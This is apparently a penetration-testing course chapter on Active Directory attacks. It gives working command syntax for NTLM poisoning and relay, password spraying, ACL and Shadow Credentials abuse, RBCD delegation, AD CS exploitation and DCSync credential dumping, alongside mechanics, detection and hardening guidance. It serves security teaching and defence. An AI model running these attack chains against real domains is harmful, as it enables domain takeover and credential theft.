---
title: "Active Directory Attacks: Poisoning, ACLs, Trusts & DCSync"
description: "Complete AD exploitation playbook with exact tool syntax: LLMNR/NBT-NS poisoning, NTLM relay, lockout-safe spraying, ACL/Shadow Credentials abuse, Kerberos delegation (Unconstrained/Constrained/RBCD), PetitPotam/noPac/PrintNightmare, AD CS (ESC1-ESC8), Trusts, DCSync, and hardening."
chapter: 10
phase: "Active Directory"
difficulty: "advanced"
order: 10
tags: ["active-directory", "ntlmrelayx", "dcsync", "kerberos", "acls", "trusts", "adcs", "coercion"]
relatedLinks:
  - label: "Kerberoasting & AS-REP Roasting (Full Guide)"
    href: "/blog/kerberoasting-and-asrep-roasting/"
  - label: "Forest & Sauna — HTB AD Notes"
    href: "/labs/forest/"
---

## Operational Flow

Enterprise Active Directory compromises follow a repeatable chain: **initial foothold** (poisoning, relay, spraying, GPP, exposed shares) → **domain privilege escalation** (Kerberoasting, ACL/Shadow Credentials, delegation, AD CS) → **domain dominance** (`DCSync`, Golden Ticket, child-to-parent trust escalation).

---

## 1. Initial Foothold Attacks

### A. LLMNR / NBT-NS / mDNS Poisoning

When DNS fails to resolve a hostname, Windows falls back to local broadcast/multicast queries (**LLMNR** UDP `5355`, **NBT-NS** UDP `137`, **mDNS** UDP `5353`). An attacker on the same L2 segment responds to impersonate the host and capture **Net-NTLMv2** challenge-response hashes.

```bash
# Linux (Responder) — capture hashes (crack offline with hashcat -m 5600)
sudo responder -I eth0 -dwv

# Windows (Inveigh)
Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBNS Y -SMB Y
```

### B. NTLM / SMB Relay (`ntlmrelayx.py`)

When **SMB signing is disabled** (or LDAP/AD CS HTTP lacks signing/EPA), live NTLM authentication can be relayed directly to target hosts without cracking any password:

```bash
# 1. Generate list of hosts with SMB signing disabled
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# 2. Set SMB = Off and HTTP = Off in /etc/responder/Responder.conf, then start Responder
sudo responder -I eth0 -wv

# 3. Relay to SMB (dumps SAM by default, or executes command with -c)
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"

# Relay to LDAPS for ACL escalation / Shadow Credentials / RBCD:
impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support --escalate-user <YOUR_USER>
impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support --shadow-credentials --shadow-target '<COMPUTER$>'
```

> **Note:** Same-host NTLM reflection is mitigated since MS08-068. Cross-host relaying requires SMB signing (or LDAP signing / AD CS EPA) disabled on the **destination**.

### C. Lockout-Safe Password Spraying

Always check `nxc smb <DC_IP> -u <USER> -p <PASS> --pass-pol` **before** spraying. Spray **1–2 passwords across all users**, then wait beyond the lockout observation window:

```bash
# NetExec SMB spray
nxc smb <DC_IP> -u users.txt -p 'Spring2026!' --continue-on-success

# Kerberos spray (faster & quieter against some 4625 pipelines)
kerbrute passwordspray --dc <DC_IP> -d corp.local users.txt 'Spring2026!'
```

### D. Kerberoasting & AS-REP Roasting

For complete protocol internals, RC4 vs AES cryptography, Windows (`Rubeus`) + Linux (`Impacket`) workflows, and Hashcat modes (`13100`, `19700`, `18200`), see [Kerberoasting & AS-REP Roasting](/blog/kerberoasting-and-asrep-roasting/).

---

## 2. ACL Abuse & Shadow Credentials (`bloodyAD` / `pywhisker`)

```bash
# ForceChangePassword (reset target password directly)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' set password '<TARGET>' 'NewP@ss2026!'

# AddMember (add controlled principal to privileged group)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add groupMember '<GROUP>' '<USER>'

# GenericAll / GenericWrite -> Shadow Credentials (writes msDS-KeyCredentialLink, no password reset!)
pywhisker -d corp.local -u '<USER>' -p '<PASS>' --target '<TARGET>' --action add --filename shadow
certipy-ad auth -pfx shadow.pfx -dc-ip <DC_IP>

# Grant yourself DCSync rights via WriteDacl / GenericAll on domain root
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add genericAll 'DC=corp,DC=local' '<USER>'
```

> **Why Shadow Credentials works without resetting the password:** Active Directory stores alternate asymmetric public keys (`KEYCREDENTIALLINK_BLOB` / X.509 certificate metadata) inside the target's `msDS-KeyCredentialLink` attribute for Windows Hello for Business. Writing an attacker-generated public key allows PKINIT authentication (`AS-REQ` signed with the private key). In configurations where the KDC returns credential information in the PAC, the resulting ticket can expose the account's NT hash via `UnPAC-the-Hash`, enabling offline extraction without modifying `unicodePwd` or disrupting the user. Whether the hash is returned depends on KDC/account encryption configuration and policy; the immediate impact is still authentication as the target account.

---

## 3. Kerberos Delegation & `S4U` Abuse

Kerberos Delegation solves the double-hop problem—allowing a service or server to impersonate incoming users to downstream services.

| Delegation Type | Risk | Key Commands |
|---|---|---|
| **Unconstrained Delegation** | Compromise host → steal TGT of **any** user (including DA / `DC$`) authenticating to it | Coerce DC auth (`PetitPotam`) while capturing TGTs with `Rubeus.exe monitor /interval:5` |
| **Constrained Delegation (KCD)** | Host can request ST for any user to listed `msDS-AllowedToDelegateTo` SPNs (`S4U2Self` + `S4U2Proxy`) | `impacket-getST -spn cifs/target.corp.local -impersonate Administrator -dc-ip <DC_IP> corp.local/svc:'pass'` |
| **RBCD (Resource-Based)** | Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on target computer object | Add fake computer (`impacket-addcomputer`), write RBCD attribute (`impacket-rbcd`), impersonate DA via `impacket-getST` |

```bash
# Complete RBCD chain (requires Write/GenericAll on target computer + ms-DS-MachineAccountQuota > 0)
impacket-addcomputer -computer-name 'FAKEPC$' -computer-pass 'Pass123!' -dc-ip <DC_IP> corp.local/'<USER>':'<PASS>'
impacket-rbcd -delegate-from 'FAKEPC$' -delegate-to 'TARGET$' -action write -dc-ip <DC_IP> corp.local/'<USER>':'<PASS>'
impacket-getST -spn 'cifs/target.corp.local' -impersonate Administrator -dc-ip <DC_IP> corp.local/'FAKEPC$':'Pass123!'
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@target.corp.local
```

> **How `S4U2Self` + `S4U2Proxy` mints an `Administrator` ticket internally:**
> 1. **`S4U2Self`**: `FAKEPC$` sends a `TGS-REQ` with `PA-FOR-USER` naming `Administrator` to itself. Because `FAKEPC$` holds a valid TGT and requests a ticket **for itself**, the KDC trusts it and returns a service ticket for `Administrator -> FAKEPC$` (including a signed PAC). *(In RBCD, the KDC issues this ticket even when `FAKEPC$` lacks `TRUSTED_TO_AUTH_FOR_DELEGATION`.)*
> 2. **`S4U2Proxy`**: `FAKEPC$` embeds that `S4U2Self` ticket in `additional-tickets` and asks the KDC for `cifs/target.corp.local`. The KDC inspects **`TARGET$`**'s `msDS-AllowedToActOnBehalfOfOtherIdentity` security descriptor; seeing `FAKEPC$` allowed, it issues a real `Administrator -> cifs/target.corp.local` service ticket.

---

## 4. Notable Coercion & AD CVEs

Verify patch levels and **authorization scope** before testing:

- **PetitPotam (`MS-EFSRPC`) / PrinterBug (`MS-RPRN`):** Coerce a DC or server to initiate outbound NTLM authentication—lethal when chained with **Unconstrained Delegation** or **AD CS ESC8**.
- **PrintNightmare (`CVE-2021-34527`):** Loads an arbitrary DLL via Print Spooler (`Spooler`).
- **noPac (`CVE-2021-42278` / `CVE-2021-42287`):** `sAMAccountName` spoofing + Kerberos PAC confusion allowing a low-priv user to obtain a Domain Admin service ticket.

---

## 5. AD CS (Certificate Services) Abuse (`certipy-ad`)

```bash
# 1. Enumerate vulnerable templates, CAs & HTTP enrollment endpoints
certipy-ad find -u '<USER>' -p '<PASS>' -dc-ip <DC_IP> -vulnerable -stdout

# 2. ESC1: enroll certificate specifying Domain Admin UPN in SAN
certipy-ad req -u '<USER>' -p '<PASS>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<VULN_TEMPLATE>' -upn 'Administrator@corp.local'

# 3. Authenticate via PKINIT -> returns TGT (.ccache) + NT hash (UnPAC-the-Hash)
certipy-ad auth -pfx administrator.pfx -dc-ip <DC_IP>

# 4. ESC8: HTTP Web Enrollment relay (chain with PetitPotam!)
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

---

## 6. Domain Trusts & `DCSync`

```powershell
# Enumerate trusts from Windows
Get-DomainTrust
Get-DomainTrustMapping
nltest /domain_trusts /all_trusts
```

- **Child → Parent Domain (same forest):** Forge an `ExtraSids` Golden Ticket adding `<ROOT_DOMAIN_SID>-519` (`Enterprise Admins`) to cross into the parent domain.
- **Cross-Forest Trust:** Enumerate foreign group memberships, shared ACLs, cross-trust Kerberoasting, and MSSQL links.

```bash
# DCSync (requires GetChanges + GetChangesAll on domain root)
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<DC_IP> -just-dc-ntlm
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
```

```cmd
# Windows (Mimikatz)
lsadump::dcsync /domain:corp.local /user:krbtgt
```

---

## 7. Mechanics, Limits & Defensive Telemetry

### Poisoning and Relay Prerequisites
LLMNR/NBT-NS/mDNS poisoning depends on name-resolution fallback being enabled and a victim sending a lookup for a name the attacker can answer on the same broadcast/multicast domain; switched/segmented networks, disabled protocols, or client-side DNS suffixes reduce exposure. Captured Net-NTLMv2 is an offline-crackable response, not a reusable hash for pass-the-hash; success depends on the password strength and challenge/response details. If NTLM is disabled or outbound SMB is blocked, poisoning may be ineffective.

NTLM relay requires the attacker to redirect/coerce an authentication exchange to a destination that accepts NTLM and does not enforce an integrity channel (SMB signing required, LDAP signing + channel binding/EPA, AD CS EPA, etc.). The relayed identity's privileges decide impact: relaying a domain user to LDAP could allow ACL/Shadow Credentials changes only if the user has rights or the relay tool can exploit a misconfiguration; relaying a machine account or admin may yield more. Same-host reflection was mitigated long ago (MS08-068), but cross-host relay and coerce-and-relay chains remain common. SMB signing defaults vary by Windows version/SKU and must be verified, not assumed.

### Password Spraying Safety
Lockout thresholds can be enforced by domain policy or fine-grained password policies on specific users/groups; existing bad-password counts, observation windows, and Kerberos/NTLM failure counters matter. A spray pattern that tries one password per user and waits may still lock accounts if previous attempts were made or if policy differs by OU/group. Check `--pass-pol` where possible, understand the organization's policy, use low-volume attempts and stop-on-success, and monitor for lockouts. Kerberos spraying can avoid some SMB/4625 paths but still produces DC events (`4771`/`4768` patterns) and is not invisibility.

### ACL and Shadow Credentials Mechanics
- **ACL rights are not all equal:** `GenericAll` includes many standard rights; `WriteDacl` lets you modify the object's DACL (subject to ownership/security descriptors), `WriteOwner` lets you take ownership then change the DACL, and `ForceChangePassword` is an extended right (`User-Force-Change-Password`). Some operations require account flags/constraints (e.g., target not protected, password policy, or specific attribute permissions). Verify the effective right on the object, not just a BloodHound edge, because inheritance and deny ACEs matter.
- **Shadow Credentials (`msDS-KeyCredentialLink`):** Requires write permission on that attribute (often via `GenericWrite`/`GenericAll`) and a KDC/domain supporting PKINIT/Windows Hello for Business key credentials. The attacker generates a key pair/certificate, writes the key credential blob, then authenticates with PKINIT; this creates a TGT and may return the NT hash via UnPAC-the-Hash depending on KDC/account configuration. Cleanup/removal of the credential link is required to restore state, and the modification itself is auditable (`5136` directory service changes when auditing is enabled).
- **Privilege escalation via domain root:** Modifying domain-root ACLs to grant replication rights (`DS-Replication-Get-Changes`/`-All`) enables DCSync. `GenericAll`/`WriteDacl` on the domain object can permit such ACL modification if the attacker can write the DACL; this is a Tier-0 change and should be alerted.

### Delegation Mechanics and Caveats
- **Unconstrained delegation:** A computer/user account with `TRUSTED_FOR_DELEGATION` can receive a forwardable TGT from any authenticating user and impersonate them to other services. Coercing a DC to authenticate to such a host (PetitPotam/PrinterBug) can yield a DC machine TGT, enabling DCSync. Protections: mark sensitive accounts "Account is sensitive and cannot be delegated", add to Protected Users, remove unconstrained delegation, disable Print Spooler/coercion surfaces where possible.
- **Constrained delegation (KCD):** `msDS-AllowedToDelegateTo` lists allowed target SPNs; `S4U2Self` + `S4U2Proxy` allows impersonation when permitted (with or without protocol transition depending on `TRUSTED_TO_AUTH_FOR_DELEGATION`). KCD does not give access to arbitrary services beyond the configured SPNs, but those SPNs can be high impact.
- **Resource-based constrained delegation (RBCD):** Controlled by the target resource's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute, so an attacker with write access to a computer object can configure delegation from a controlled account (e.g., created machine account if `ms-DS-MachineAccountQuota > 0`) and obtain service tickets as arbitrary users. `S4U2Self` issues a ticket for the controlled service account without requiring `TRUSTED_TO_AUTH_FOR_DELEGATION`, and the KDC then checks the target's RBCD attribute for `S4U2Proxy`. Mitigations: set `ms-DS-MachineAccountQuota = 0`, restrict who can write computer object attributes, protect privileged accounts, and monitor attribute changes.
- **Ticket forgery:** Golden Tickets require the domain `krbtgt` key and can forge TGTs/PACs; Silver Tickets require the target service account key and only grant access to that service. `krbtgt` password rotation (twice to invalidate existing tickets) and monitoring anomalous ticket lifetimes/encryption types help, though forged tickets may look valid until keys rotate.

### Coercion and AD CS
- **Coercion protocols** (PetitPotam/MS-EFSRPC, PrinterBug/MS-RPRN, and variants) cause a target to authenticate to an attacker-controlled SMB/HTTP endpoint. Success depends on patch level, service availability, and authentication/coercion hardening (RPC restrictions, disabling spooler, patching). Coercion alone yields authentication, not code execution; chaining with relay or unconstrained delegation is what creates compromise.
- **AD CS ESC families:** Certificate template and CA misconfigurations permit enrollment as privileged principals, client authentication with weak mapping, relay to web enrollment, or CA takeover. `certipy-ad find -vulnerable` enumerates known ESC patterns, but the categories evolve (ESC1–ESC13 and beyond) and each has specific prerequisites (template permissions, EKU, SAN flags, `msPKI-Certificate-Name-Flag`, enrollment agent rights, `EDITF_ATTRIBUTESUBJECTALTNAME2`, CA ACLs). Issued certificates are credentials: revocation, template fixes, CA hardening, EPA, and monitoring issuance (`4886`/`4887`) are key.
- **DCSync and trusts:** DCSync requires replication rights and network access to a DC; it does not by itself give code execution or passwords for every account, and `krbtgt` key extraction enables Golden Tickets. Cross-forest attacks depend on trust direction, SID filtering, selective authentication, and shared identities/groups; ExtraSids works where SID filtering permits it and the attacker has the child `krbtgt` key and parent domain SID.

### Defensive Telemetry and Operational Limits
Watch for changes to ACLs, `msDS-KeyCredentialLink`, `msDS-AllowedToActOnBehalfOfOtherIdentity`, userAccountControl flags, GPO links, SPNs, and trust attributes; enable auditing on directory service changes (`5136`, `5137`, `4662`). Network/identity telemetry: Responder-like poisoning responses, NTLM relay to LDAP/SMB/HTTP, unusual authentication from machine accounts, Kerberos ticket anomalies, AD CS enrollment bursts, and outbound SMB coercion from DCs/servers. Limits: many attacks use legitimate protocols and credentials, so detection requires baselining normal administrative patterns. All exploitation must be authorized and scoped; coercing DCs or modifying ACLs can disrupt production and requires careful cleanup/reporting.

---

## 8. Defensive Detection, Hardening & References

- Disable **LLMNR**, **NBT-NS**, and **WPAD** via GPO.
- **Require SMB Signing**, **LDAP Signing + Channel Binding**, and **AD CS EPA** across all domain hosts.
- Set **`ms-DS-MachineAccountQuota = 0`** and disable Print Spooler on Domain Controllers.
- Monitor **Event ID `4662`** (replication GUIDs `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` / `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`) for `DCSync`, **`4769`** (`0x17` RC4) for Kerberoasting, and **`4886`/`4887`** for suspicious AD CS certificate issuance.
- Protect Tier-0 accounts (Protected Users / sensitive-account flags), restrict ACL changes, rotate `krbtgt` after suspected compromise, and monitor Shadow Credentials/RBCD attribute modifications (`5136`).

- SpecterOps — [Certified Pre-Owned: Abusing AD CS](https://posts.specterops.io/certified-pre-owned-d95910965cd2)
- Certipy — [Official GitHub Documentation](https://github.com/ly4k/Certipy)
- Microsoft Learn — [Protected Users Security Group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- MITRE ATT&CK — [T1003.006: DCSync](https://attack.mitre.org/techniques/T1003/006/), [T1557.001: LLMNR/NBT-NS Poisoning](https://attack.mitre.org/techniques/T1557/001/), [T1649: AD CS Abuse](https://attack.mitre.org/techniques/T1649/)
